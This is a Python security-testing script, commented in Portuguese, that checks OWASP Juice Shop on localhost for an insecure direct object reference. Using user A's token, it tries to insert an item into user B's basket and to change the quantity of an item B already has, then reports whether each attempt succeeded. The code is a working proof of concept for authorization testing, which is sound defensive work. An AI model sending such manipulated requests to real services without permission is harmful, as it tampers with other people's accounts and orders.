#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — WSTG-ATHZ-04 (IDOR de Escrita em Carrinho)
Alvo: OWASP Juice Shop (http://localhost:3000)
Objetivo: Com dois usuários de teste descartáveis A e B, autenticar como A e tentar
separadamente:
  1. Inserir um item no carrinho de B (POST /api/BasketItems informando BasketId de B).
  2. Alterar um item existente no carrinho de B (PUT /api/BasketItems/:id do item de B).
Verificando se a API nega cada operação (401/403) e reportando os resultados separadamente.
"""

import uuid
import requests

BASE_URL = "http://localhost:3000"
TIMEOUT = 10


def setup_user(tag: str) -> dict:
    uid = uuid.uuid4().hex[:8]
    email = f"wstg_manip_{tag}_{uid}@test.local"
    password = f"Pass!{uid}"
    reg = requests.post(
        f"{BASE_URL}/api/Users",
        json={
            "email": email,
            "password": password,
            "passwordRepeat": password,
            "securityQuestion": {"id": 1, "question": "Your eldest siblings middle name?"},
            "securityAnswer": "test",
        },
        timeout=TIMEOUT,
    )
    reg.raise_for_status()
    user_id = reg.json()["data"]["id"]

    login = requests.post(
        f"{BASE_URL}/rest/user/login",
        json={"email": email, "password": password},
        timeout=TIMEOUT,
    )
    login.raise_for_status()
    auth = login.json()["authentication"]
    return {
        "tag": tag,
        "email": email,
        "user_id": user_id,
        "basket_id": auth["bid"],
        "token": auth["token"],
    }


def get_basket_items(token: str, basket_id: int) -> list[dict]:
    resp = requests.get(
        f"{BASE_URL}/rest/basket/{basket_id}",
        headers={"Authorization": f"Bearer {token}"},
        timeout=TIMEOUT,
    )
    if resp.status_code == 200:
        return resp.json().get("data", {}).get("Products", [])
    return []


def run_wstg_manipulate_basket_test():
    print("=" * 78)
    print("TESTE DE VERIFICAÇÃO DEFENSIVA — WSTG-ATHZ-04 (IDOR de Escrita: Inserção e Alteração)")
    print("=" * 78)

    user_a = setup_user("UserA")
    user_b = setup_user("UserB")
    headers_a = {"Authorization": f"Bearer {user_a['token']}"}
    headers_b = {"Authorization": f"Bearer {user_b['token']}"}

    print(f"[Setup] Usuário A: user_id={user_a['user_id']}, basket_id={user_a['basket_id']}")
    print(f"[Setup] Usuário B: user_id={user_b['user_id']}, basket_id={user_b['basket_id']}")

    # Usuário B adiciona legitimamente 1 unidade do Produto 1 ao seu próprio carrinho
    seed_resp = requests.post(
        f"{BASE_URL}/api/BasketItems",
        headers=headers_b,
        json={"ProductId": 1, "BasketId": str(user_b["basket_id"]), "quantity": 1},
        timeout=TIMEOUT,
    )
    seed_resp.raise_for_status()
    item_b_id = seed_resp.json()["data"]["id"]
    print(f"[Setup] Usuário B adicionou Produto 1 ao próprio carrinho -> BasketItem.id={item_b_id} (quantity=1)")

    # -------------------------------------------------------------------------
    # OPERAÇÃO 1: Usuário A tenta INSERIR um novo item no carrinho de B
    # -------------------------------------------------------------------------
    print("\n--- Operação 1: Inserção Direta de Item no Carrinho de B (POST /api/BasketItems) ---")
    insert_payload = {
        "ProductId": 2,
        "BasketId": str(user_b["basket_id"]),
        "quantity": 1,
    }
    resp_insert = requests.post(
        f"{BASE_URL}/api/BasketItems",
        headers=headers_a,
        json=insert_payload,
        timeout=TIMEOUT,
    )
    insert_allowed = resp_insert.status_code in (200, 201)
    print(f"  Requisição: POST /api/BasketItems com BasketId={user_b['basket_id']} (Token de A)")
    print(f"  Resposta  : HTTP {resp_insert.status_code} | Corpo: {resp_insert.text.strip()[:100]}")
    if insert_allowed:
        print("  Resultado : FALHA DE CONTROLE (Inserção direta no carrinho de outro usuário foi aceita!)")
    else:
        print(f"  Resultado : CONTROLADO (A API bloqueou a inserção direta com BasketId divergente: HTTP {resp_insert.status_code})")

    # -------------------------------------------------------------------------
    # OPERAÇÃO 2: Usuário A tenta ALTERAR um item já existente no carrinho de B
    # -------------------------------------------------------------------------
    print("\n--- Operação 2: Alteração de Item Existente no Carrinho de B (PUT /api/BasketItems/:id) ---")
    update_payload = {"quantity": 7}
    resp_update = requests.put(
        f"{BASE_URL}/api/BasketItems/{item_b_id}",
        headers=headers_a,
        json=update_payload,
        timeout=TIMEOUT,
    )
    print(f"  Requisição: PUT /api/BasketItems/{item_b_id} com {update_payload} (Token de A)")
    print(f"  Resposta  : HTTP {resp_update.status_code} | Corpo: {resp_update.text.strip()[:100]}")

    # Verifica estado real no carrinho de B
    items_b_after = get_basket_items(user_b["token"], user_b["basket_id"])
    updated_qty = None
    for prod in items_b_after:
        bi = prod.get("BasketItem", {})
        if bi.get("id") == item_b_id:
            updated_qty = bi.get("quantity")

    update_allowed = resp_update.status_code == 200 and updated_qty == 7
    if update_allowed:
        print(f"  Verificação no carrinho de B: BasketItem.id={item_b_id} agora possui quantity={updated_qty} (era 1)")
        print("  Resultado : FALHA DE CONTROLE (IDOR de escrita confirmado em PUT /api/BasketItems/:id)")
    else:
        print("  Resultado : CONTROLADO (Alteração negada)")

    print("\n" + "=" * 78)
    print("RELATÓRIO SEPARADO POR OPERAÇÃO (WSTG-ATHZ-04)")
    print("=" * 78)
    print(
        f"1. Operação de INSERÇÃO (POST /api/BasketItems com BasketId de B) : "
        f"{'VULNERÁVEL' if insert_allowed else f'BLOQUEADA CORRETAMENTE (HTTP {resp_insert.status_code})'}"
    )
    print(
        f"2. Operação de ALTERAÇÃO (PUT /api/BasketItems/{item_b_id} de B por A)   : "
        f"{'VULNERÁVEL (HTTP 200 - quantidade alterada de 1 para 7)' if update_allowed else 'BLOQUEADA CORRETAMENTE'}"
    )
    print("=" * 78)


if __name__ == "__main__":
    run_wstg_manipulate_basket_test()
